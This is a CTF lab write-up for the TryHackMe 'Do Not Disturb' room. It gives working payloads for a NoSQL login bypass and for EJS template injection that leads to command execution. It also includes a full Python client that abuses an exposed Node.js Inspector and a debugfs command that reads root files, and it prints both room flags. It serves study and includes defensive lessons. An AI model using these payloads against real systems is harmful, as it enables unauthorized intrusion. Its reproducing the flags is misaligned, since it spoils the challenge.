---
layout: default
title: "TryHackMe Hacker Holidays 2026 Day 7: Do Not Disturb Writeup"
description: "Complete TryHackMe Do Not Disturb Day 7 Boot2Root walkthrough. Learn NoSQL injection, EJS SSTI, Node.js Inspector exploitation using CDP, and Linux disk-group privilege escalation."
permalink: /writeups/hacker-holidays-2026/day-07-do-not-disturb/
date: 2026-12-26
author: Arpit Kumar
tags:
  - TryHackMe
  - Hacker Holidays 2026
  - Do Not Disturb
  - Boot2Root
  - NoSQL Injection
  - EJS SSTI
  - Node.js Inspector
  - Chrome DevTools Protocol
  - Linux Privilege Escalation
  - Cybersecurity
---

# TryHackMe Hacker Holidays 2026 — Day 7: Do Not Disturb

**Room:** Do Not Disturb  
**Event:** Hacker Holidays 2026 — Day 7  
**Category:** Boot2Root  
**Difficulty:** Medium  
**Points:** 90  
**Platform:** TryHackMe  
**Author:** Arpit Kumar

**Topics Covered:** NoSQL Injection, Authentication Bypass, EJS Server-Side Template Injection (SSTI), Remote Code Execution (RCE), Node.js Inspector, Chrome DevTools Protocol (CDP), Linux Privilege Escalation, and Raw Disk Access.

> **Spoiler Warning:** This walkthrough contains the complete exploitation process and both room flags. Attempt the room yourself before following the solutions.

---

## 1. Room Overview

The objective of the TryHackMe Hacker Holidays 2026 Day 7 room, **Do Not Disturb**, is to compromise the Byte Lotus poolside application and recover both the user and root flags.

The challenge starts with a web application built using Node.js and Express. The application provides a staff login page and a confirmation-template preview feature.

During enumeration, I discovered that the authentication mechanism could be bypassed using a NoSQL-style injection payload. After gaining access to the staff console, I identified an EJS template preview function that was vulnerable to Server-Side Template Injection (SSTI).

By exploiting the template rendering functionality, I achieved operating-system command execution as the `poolside` user.

Further enumeration revealed another Node.js process running as `pipelinesvc`. This process exposed a local Node.js Inspector interface on port `9229`.

Using the Chrome DevTools Protocol (CDP), I accessed the debugging interface and executed commands in the context of the `pipelinesvc` process.

Finally, I discovered that `pipelinesvc` belonged to the Linux `disk` group. This group membership provided access to a raw block device, allowing me to use `debugfs` to read the root flag.

### Attack Path Overview

1. Enumerate the target using Nmap.
2. Identify the web application and discover directories using FFUF.
3. Bypass the login using NoSQL injection.
4. Access the staff console.
5. Identify and confirm EJS SSTI.
6. Achieve command execution as `poolside`.
7. Retrieve the user flag.
8. Enumerate local ports, processes, and permissions.
9. Discover the Node.js Inspector on port `9229`.
10. Create a Python CDP helper.
11. Execute commands as `pipelinesvc`.
12. Identify the `disk` group privilege.
13. Use `debugfs` to retrieve the root flag.

---

## 2. Lab Setup and Target Information

I started the TryHackMe AttackBox and launched the Do Not Disturb lab machine.

The room provided the following network information:

| Machine | IP Address |
|---|---|
| AttackBox | `10.144.128.9` |
| Target | `10.144.130.103` |

The target address may differ between lab sessions. Always use the IP address assigned to your own machine.

### Configure environment variables

I configured the target and attacker IP addresses:

```bash
export TARGET=10.144.130.103
export LHOST=10.144.128.9
```

`TARGET` is used throughout the walkthrough to simplify commands.

`LHOST` stores the AttackBox address, although a reverse shell is not required for this exploitation path.

---

## 3. Enumeration — Nmap Port Scan

I started with a full TCP port scan to identify available services.

```bash
nmap -Pn -sC -sV -p- -T4 -oN nmap.txt $TARGET
```

### Scan Results

The scan identified two open TCP ports.

| Port | Service | Version / Details |
|---|---|---|
| 22/tcp | SSH | OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 |
| 80/tcp | HTTP | Node.js / Express |

All other scanned TCP ports were reported as closed.

### Initial Assessment

Port 80 was the primary attack surface because it hosted the Byte Lotus web application.

Port 22 was noted for later investigation in case SSH credentials became available.

---

## 4. Web Enumeration — Homepage and Directory Discovery

After identifying the HTTP service, I inspected the homepage.

```bash
curl -i http://$TARGET/
```

The application returned:

```text
HTTP/1.1 200 OK
X-Powered-By: Express
Content-Type: text/html; charset=utf-8
```

The website title was:

```text
Byte Lotus — Poolside
```

The homepage displayed a staff / guest login form.

The form submitted a POST request to:

```text
/login
```

It contained two fields:

```text
username
password
```

### Directory Enumeration with FFUF

I used FFUF to discover additional web routes.

```bash
ffuf -u http://$TARGET/FUZZ \
-w /usr/share/wordlists/dirb/common.txt \
-mc 200,301,302,403 \
-t 40
```

### Interesting Results

| Endpoint | HTTP Status | Observation |
|---|---:|---|
| `/` | 200 | Main application page |
| `/logout` | 302 | Logout / session route |
| `/staff` | 403 | Protected staff console |

The `/staff` endpoint was particularly interesting because it returned HTTP 403 without authentication.

This indicated that the route existed but required an authenticated session.

The next step was to investigate the login functionality.

---

## 5. Initial Access — NoSQL Injection Authentication Bypass

The login form accepted the parameters `username` and `password`.

I tested whether the application handled object-style input as expected from a vulnerable NoSQL authentication query.

The following payload used the MongoDB-style `$ne` operator, meaning "not equal".

### Authentication Bypass Payload

```bash
curl -sS -i -c jar.txt \
-X POST "http://$TARGET/login" \
--data 'username[$ne]=x&password[$ne]=x'
```

### Observed Response

The application returned:

```http
HTTP/1.1 302 Found
Location: /staff
Set-Cookie: connect.sid=...
```

The important observations were:

- The response redirected to `/staff`.
- A `connect.sid` session cookie was issued.
- The session cookie was saved in `jar.txt`.

The `$ne` operator is commonly used in document-database queries to represent a not-equal comparison.

In this challenge, submitting object-style parameters instead of ordinary strings allowed the login check to be bypassed.

### Access the Staff Console

I reused the session cookie to request the protected page.

```bash
curl -sS -i -b jar.txt http://$TARGET/staff
```

The server returned:

```http
HTTP/1.1 200 OK
```

The page displayed the Cabana Desk staff console.

The application also confirmed:

```text
Signed in as attendant
```

**Result:** Authentication bypass successful.

---

## 6. Discovering the EJS Template Preview Function

After authentication, I inspected the staff console.

The page contained a confirmation-template form.

The form submitted data to:

```text
POST /staff/preview
```

The important part of the HTML was:

```html
<form method="post" action="/staff/preview">
  <textarea name="template">
    Dear <%= guest %>, your Byte Lotus cabana is confirmed.
  </textarea>
</form>
```

The application explicitly identified the template language as EJS.

EJS is a JavaScript templating engine that allows expressions to be embedded inside HTML templates.

The following syntax is commonly used to evaluate JavaScript expressions:

```ejs
<%= expression %>
```

Because the application accepted a template supplied through a POST request, I investigated whether the submitted expression was evaluated server-side.

---

## 7. Confirming EJS Server-Side Template Injection

Before attempting operating-system command execution, I used a harmless arithmetic expression.

### SSTI Test

```bash
curl -sS -i -b jar.txt \
-X POST "http://$TARGET/staff/preview" \
--data-urlencode 'template=<%= 7*7 %>'
```

### Observed Result

The preview section returned:

```text
49
```

This confirmed that the user-controlled template was evaluated on the server.

The application was therefore vulnerable to EJS Server-Side Template Injection (SSTI).

**Result:** EJS template evaluation confirmed.

---

## 8. EJS SSTI to Remote Code Execution

After confirming SSTI, I investigated whether the template context could access Node.js modules.

The Node.js `child_process` module provides functionality for executing operating-system commands.

I used it to run a basic identity command.

### Command Execution Test

```bash
curl -sS -b jar.txt \
-X POST "http://$TARGET/staff/preview" \
--data-urlencode "template=<%= process.mainModule.require('child_process').execSync('id').toString() %>"
```

### Observed Output

```text
uid=996(poolside) gid=996(poolside) groups=996(poolside)
```

This confirmed that arbitrary operating-system commands were being executed in the context of the `poolside` account.

### Initial Foothold

| Property | Value |
|---|---|
| Username | `poolside` |
| UID | `996` |
| Primary GID | `996` |
| Working directory | `/opt/poolside` |

**Result:** Remote code execution as `poolside` confirmed.

---

## 9. User Flag Discovery and Local Enumeration

With command execution established, I began local enumeration.

I checked the current user, group memberships, working directory, home directory, possible user flag locations, listening services, and running processes.

### Enumeration Command

```bash
curl -sS -b jar.txt \
-X POST "http://$TARGET/staff/preview" \
--data-urlencode "template=<%= process.mainModule.require('child_process').execSync('whoami; id; pwd; ls -la /home/poolside; echo USER_FLAGS; find /home -maxdepth 3 -type f -name user.txt -print 2>/dev/null; echo LISTENERS; ss -lntp 2>/dev/null; echo PROCESSES; ps -ef').toString() %>"
```

### Important Findings

The output confirmed:

```text
poolside
uid=996(poolside) gid=996(poolside) groups=996(poolside)
/opt/poolside
```

The home directory contained:

```text
/home/poolside/user.txt
```

### Listening Services

The listening-port enumeration revealed:

```text
127.0.0.1:9229
```

Port `9229` was particularly interesting because it is commonly associated with the Node.js Inspector.

### Process Enumeration

The process list revealed two Node.js applications:

```text
pipelinesvc  607  1  /usr/bin/node --inspect=127.0.0.1:9229 processor.js
poolside     609  1  /usr/bin/node app.js
```

The important discovery was:

```text
/usr/bin/node --inspect=127.0.0.1:9229 processor.js
```

This process was running as `pipelinesvc`, a different user from the compromised web application account.

Its Inspector interface was bound to localhost on port `9229`.

This suggested a possible privilege-escalation path through the debugging interface.

### Retrieve the User Flag

I read the flag directly from the discovered file.

```bash
curl -sS -b jar.txt \
-X POST "http://$TARGET/staff/preview" \
--data-urlencode "template=<%= process.mainModule.require('child_process').execSync('cat /home/poolside/user.txt').toString() %>"
```

### User Flag

```text
THM{w4rm_s3ss10n_h1j4ck3d}
```

**Result:** User flag successfully retrieved from `/home/poolside/user.txt`.

---

## 10. Investigating the Node.js Inspector

The next step was to investigate the local Node.js Inspector service.

The Inspector provides a debugging interface that supports the Chrome DevTools Protocol (CDP).

I queried its target-discovery endpoint from the target machine using the existing command-execution primitive.

### Inspector Discovery

```bash
curl -sS -b jar.txt \
-X POST "http://$TARGET/staff/preview" \
--data-urlencode "template=<%= process.mainModule.require('child_process').execSync('curl -s http://127.0.0.1:9229/json/list').toString() %>"
```

### Observed Response

The endpoint returned information about the Node.js process.

An important field was:

```json
{
  "description": "node.js instance",
  "title": "processor.js",
  "type": "node",
  "url": "file:///opt/pipelinesvc/telemetry/processor.js",
  "webSocketDebuggerUrl": "ws://127.0.0.1:9229/8a128ebc-a443-4842-b5aa-263e01e1c90c"
}
```

The WebSocket identifier is generated dynamically and can differ between machine instances.

The important information was the Inspector endpoint:

```text
127.0.0.1:9229
```

And the inspected application:

```text
/opt/pipelinesvc/telemetry/processor.js
```

### Check Python and Device Permissions

I also checked the available Python version, block-device permissions, and the presence of `debugfs`.

```bash
curl -sS -b jar.txt \
-X POST "http://$TARGET/staff/preview" \
--data-urlencode "template=<%= process.mainModule.require('child_process').execSync('python3 --version; ls -l /dev/nvme0n1p1; ls -l /usr/sbin/debugfs').toString() %>"
```

### Observed Results

```text
Python 3.12.3
```

The block device permissions were:

```text
brw-rw---- 1 root disk ... /dev/nvme0n1p1
```

The `debugfs` utility was also available:

```text
-rwxr-xr-x ... /usr/sbin/debugfs
```

These findings indicated that access to the `disk` group could provide access to the filesystem through the block device.

---

## 11. Node.js Inspector Exploitation Using Chrome DevTools Protocol

The Node.js Inspector supports the Chrome DevTools Protocol (CDP) over WebSocket.

I created a small Python client to communicate with the Inspector and send a `Runtime.evaluate` request.

The helper was first created on the AttackBox, then transferred to the target through the existing EJS command-execution primitive.

### 11.1 Create the Python CDP Helper

On the AttackBox, I created the following file:

```bash
cat > /tmp/cdp.py <<'PY'
import socket, base64, os, json, struct, sys
import urllib.request
from urllib.parse import urlparse

cmd = base64.b64decode(sys.argv[1]).decode()

targets = json.load(urllib.request.urlopen(
    "http://127.0.0.1:9229/json/list"
))

path = urlparse(
    targets[0]["webSocketDebuggerUrl"]
).path

s = socket.create_connection(("127.0.0.1", 9229))

key = base64.b64encode(os.urandom(16)).decode()

request = (
    f"GET {path} HTTP/1.1\r\n"
    "Host: 127.0.0.1:9229\r\n"
    "Upgrade: websocket\r\n"
    "Connection: Upgrade\r\n"
    f"Sec-WebSocket-Key: {key}\r\n"
    "Sec-WebSocket-Version: 13\r\n\r\n"
)

s.sendall(request.encode())

response = b""

while b"\r\n\r\n" not in response:
    response += s.recv(1)

if b"101 Switching Protocols" not in response:
    raise RuntimeError(
        response.decode(errors="replace")
    )

def exact(n):
    data = b""

    while len(data) < n:
        part = s.recv(n - len(data))

        if not part:
            raise ConnectionError("WebSocket closed")

        data += part

    return data

def send(obj):
    data = json.dumps(obj).encode()
    mask = os.urandom(4)
    length = len(data)

    header = bytearray([0x81])

    if length < 126:
        header.append(0x80 | length)

    elif length < 65536:
        header.append(0x80 | 126)
        header += struct.pack(">H", length)

    else:
        header.append(0x80 | 127)
        header += struct.pack(">Q", length)

    header += mask

    s.sendall(
        bytes(header) + bytes(
            b ^ mask[i % 4]
            for i, b in enumerate(data)
        )
    )

def receive():
    first = exact(2)

    opcode = first[0] & 0x0F
    length = first[1] & 0x7F

    if length == 126:
        length = struct.unpack(">H", exact(2))[0]

    elif length == 127:
        length = struct.unpack(">Q", exact(8))[0]

    mask = exact(4) if first[1] & 0x80 else None

    data = exact(length)

    if mask:
        data = bytes(
            b ^ mask[i % 4]
            for i, b in enumerate(data)
        )

    return opcode, data

expression = (
    "(()=>{const cp=process.mainModule.require('child_process');"
    "try{return cp.execSync(" + json.dumps(cmd) +
    ",{encoding:'utf8'});}"
    "catch(e){return String(e.stdout||'')+String(e.stderr||'')"
    "+String(e.message||e);}})()"
)

send({
    "id": 1,
    "method": "Runtime.evaluate",
    "params": {
        "expression": expression,
        "returnByValue": True
    }
})

while True:
    opcode, data = receive()

    if opcode == 8:
        break

    if opcode != 1:
        continue

    msg = json.loads(data)

    if msg.get("id") == 1:
        result = msg.get("result", {}).get("result", {})

        print(
            result.get("value", json.dumps(msg))
        )

        break

s.close()
PY
```

### 11.2 Encode the Python Helper

After creating the script, I encoded it as Base64 on the AttackBox.

```bash
CDP_B64=$(base64 -w0 /tmp/cdp.py)
```

This allowed the helper to be transferred through the already established command-execution channel.

### 11.3 Transfer and Execute the Helper on the Target

I used the EJS command-execution primitive to decode the script on the target and save it as `/tmp/cdp.py`.

```bash
curl -sS -b jar.txt \
-X POST "http://$TARGET/staff/preview" \
--data-urlencode "template=<%= process.mainModule.require('child_process').execSync('echo ${CDP_B64} | base64 -d > /tmp/cdp.py && python3 /tmp/cdp.py aWQ=').toString() %>"
```

The value:

```text
aWQ=
```

is the Base64 representation of:

```text
id
```

The Python helper connected to the target's local Node.js Inspector and submitted the command through the CDP `Runtime.evaluate` method.

### 11.4 Verify Execution as pipelinesvc

The response returned:

```text
uid=995(pipelinesvc) gid=995(pipelinesvc) groups=995(pipelinesvc),6(disk)
```

This confirmed that the CDP connection successfully executed the command in the context of the `pipelinesvc` Node.js process.

### Important Findings

| Property | Value |
|---|---|
| User | `pipelinesvc` |
| UID | `995` |
| Primary GID | `995` |
| Additional group | `disk` |
| Group ID | `6` |

**Result:** Command execution as `pipelinesvc` confirmed.

---

## 12. Privilege Escalation — Linux Disk Group and debugfs

The final privilege-escalation stage involved the Linux `disk` group.

Linux systems use groups to control access to files and devices.

In this challenge, the block device was owned by:

```text
root:disk
```

Its permissions allowed members of the `disk` group to access the device.

The `pipelinesvc` account belonged to this group:

```text
groups=995(pipelinesvc),6(disk)
```

This provided access to the underlying block device.

The `debugfs` utility can inspect and read files from an ext-family filesystem.

Because the account had the required device access, it could read the root flag directly from the filesystem.

### 12.1 Prepare the Root Flag Command

On the AttackBox, I prepared the command and encoded it using Base64.

```bash
ROOTCMD_B64=$(printf '%s' 'debugfs -R "cat /root/root.txt" /dev/nvme0n1p1 2>/dev/null' | base64 -w0)
```

The command being executed was:

```bash
debugfs -R "cat /root/root.txt" /dev/nvme0n1p1
```

### 12.2 Execute Through the CDP Helper

I passed the encoded command to the Python CDP helper.

```bash
curl -sS -b jar.txt \
-X POST "http://$TARGET/staff/preview" \
--data-urlencode "template=<%= process.mainModule.require('child_process').execSync('python3 /tmp/cdp.py ${ROOTCMD_B64}').toString() %>"
```

The execution flow was:

```text
AttackBox
   |
   v
HTTP request to /staff/preview
   |
   v
EJS template execution
   |
   v
Python CDP helper on target
   |
   v
Node.js Inspector on 127.0.0.1:9229
   |
   v
pipelinesvc execution context
   |
   v
debugfs
   |
   v
/root/root.txt
```

### 12.3 Observed Result

The command successfully returned:

```text
THM{r4w_d1sk_4cc3ss_w4s_t00_much}
```

**Result:** Root flag successfully retrieved.

The root flag was recovered through raw block-device access using the `disk` group privilege. A conventional interactive root shell was not required.

---

## 13. Final Flags

Both flags were successfully retrieved directly from the running TryHackMe machine.

| Objective | Flag | Retrieval Method |
|---|---|---|
| User | `THM{w4rm_s3ss10n_h1j4ck3d}` | Read `/home/poolside/user.txt` |
| Root | `THM{r4w_d1sk_4cc3ss_w4s_t00_much}` | Read `/root/root.txt` using `debugfs` |

### Completion Summary

| Stage | Result |
|---|---|
| Nmap enumeration | Completed |
| Web directory discovery | Completed |
| NoSQL authentication bypass | Successful |
| Staff console access | Successful |
| EJS SSTI | Confirmed |
| RCE as poolside | Successful |
| User flag | Retrieved |
| Node.js Inspector discovery | Successful |
| CDP exploitation | Successful |
| Execution as pipelinesvc | Confirmed |
| Disk group privilege abuse | Successful |
| Root flag | Retrieved |

---

## 14. Key Takeaways and Defensive Lessons

This room demonstrated how multiple application and operating-system security weaknesses can combine to result in a complete system compromise.

### 14.1 NoSQL Injection

The authentication endpoint accepted object-style parameters containing the `$ne` operator.

**Security recommendations:**

- Validate the type and structure of authentication inputs.
- Never pass untrusted request objects directly into database query filters.
- Use allow-listed query construction.
- Apply strict server-side validation.
- Add negative tests for operator-shaped values such as `$ne`.

### 14.2 EJS Server-Side Template Injection

The application evaluated user-controlled EJS templates, allowing JavaScript expressions to execute on the server.

**Security recommendations:**

- Never compile or render arbitrary user-controlled template strings.
- Treat templates as trusted application code.
- Use fixed templates with user data passed as variables.
- Apply contextual output escaping.
- Run web applications with minimum required permissions.

### 14.3 Node.js Inspector Exposure

The second Node.js process exposed its debugging interface on localhost port `9229`.

Even though the Inspector was bound to `127.0.0.1`, another compromised local process could access it.

**Security recommendations:**

- Do not enable Node.js Inspector in production unless there is a controlled operational requirement.
- Disable debugging interfaces when they are not required.
- Restrict debugging access to trusted administrators.
- Isolate application processes using separate users and security boundaries.
- Do not assume that localhost-only services are protected from compromised local applications.

### 14.4 Linux Disk Group Privileges

The `pipelinesvc` account belonged to the Linux `disk` group, providing access to a raw block device.

This demonstrated that group memberships can have security implications similar to highly privileged accounts.

**Security recommendations:**

- Avoid granting service accounts membership in the `disk` group.
- Audit Linux group memberships regularly.
- Restrict raw block-device permissions.
- Apply least-privilege principles.
- Monitor access to sensitive devices.

---

## 15. Conclusion

The TryHackMe Do Not Disturb room demonstrated how a combination of web application vulnerabilities and Linux misconfigurations can lead to complete system compromise.

The attack began with a NoSQL-style authentication bypass that provided access to the Cabana Desk staff console.

The EJS template preview functionality then allowed Server-Side Template Injection, which resulted in operating-system command execution as `poolside`.

Local enumeration revealed a second Node.js process running as `pipelinesvc`, with a debugging interface exposed on port `9229`.

Using the Chrome DevTools Protocol, I was able to execute commands through the Node.js Inspector in the context of that process.

Finally, the `pipelinesvc` account's membership in the Linux `disk` group allowed access to the underlying filesystem using `debugfs`, making it possible to retrieve the root flag.

The most important lesson from this challenge is that application-level vulnerabilities can become much more dangerous when combined with weak process isolation, exposed debugging interfaces, and excessive Linux permissions.

**Room completed: Both user and root flags successfully recovered.**

---

## 16. References and Further Reading

The following documentation provides additional information about the technologies and security concepts covered in this room.

- [TryHackMe](https://tryhackme.com/)
- [Node.js Debugging Guide](https://nodejs.org/en/learn/getting-started/debugging)
- [EJS Documentation](https://ejs.co/)
- [Chrome DevTools Protocol](https://chromedevtools.github.io/devtools-protocol/)
- [GNU debugfs Manual](https://man7.org/linux/man-pages/man8/debugfs.8.html)
- [OWASP Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Injection_Prevention_Cheat_Sheet.html)

---

**Written by Arpit Kumar**

Cybersecurity | TryHackMe | CTFs | Linux | Networking | Web Security | Ethical Hacking

[GitHub](https://github.com/arpitkumar28) | [TryHackMe Writeups Repository](https://github.com/arpitkumar28/TryHackMe)

*This writeup documents my practical learning experience in an authorized TryHackMe lab environment. All testing was performed against the assigned challenge machine.*
